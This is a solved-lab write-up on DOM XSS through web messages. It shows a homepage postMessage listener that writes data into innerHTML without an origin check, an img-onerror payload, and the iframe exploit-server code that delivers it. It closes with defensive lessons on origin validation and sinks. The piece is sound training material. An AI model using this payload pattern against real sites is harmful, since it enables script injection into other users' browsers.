# Lab 1 — DOM-based: DOM XSS using web messages

**Level:** Practitioner | **Status:** Solved

## The setup

Goal: use the exploit server to post a `message` to the target site that causes `print()` to be called.

The vulnerable listener wasn't on the product page — it was on the **homepage**, in an inline `<script>` block right after a `<div id="ads">` placeholder:

```js
window.addEventListener('message', function(e) {
    document.getElementById('ads').innerHTML = e.data;
})
```

## Why it worked

Two flaws stacked together:

1. **No origin check at all** — no `if (e.origin === ...)` anywhere, so literally any page can post a message that gets processed.
2. **Sink is `innerHTML`** — a plain `<script>` tag would be inert here, but an event-handler-based tag executes fine.

## Payload

```
<img src=x onerror=print()>
```

## Exploit server body

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="exploit()"></iframe>

<script>
    function exploit() {
        var iframe = document.querySelector('iframe');
        iframe.contentWindow.postMessage('<img src=x onerror=print()>', '*');
    }
</script>
```

`onload` matters — posting the message before the target page's listener is registered would silently do nothing.

## Finding the listener

The sink wasn't where it was first expected. `view-source:` on an individual product page, searching for `addEventListener`, came back "Phrase not found" — the listener lived on the homepage instead. **Lesson**: a `postMessage` listener can be on any page of the app, not necessarily the one with the obviously "interesting" feature; checking the homepage's own source is always a sane first move.

## General lesson for `postMessage` vulnerabilities

Always check two things independently:
1. Does the listener validate `e.origin` at all?
2. What sink is the message data written into? That determines the payload shape — same sink taxonomy as regular DOM XSS (`innerHTML`, `document.write`, `eval`, etc.).

---

[All DOM-based labs](./README.md) · [Lab 2 →](./lab-02.md)
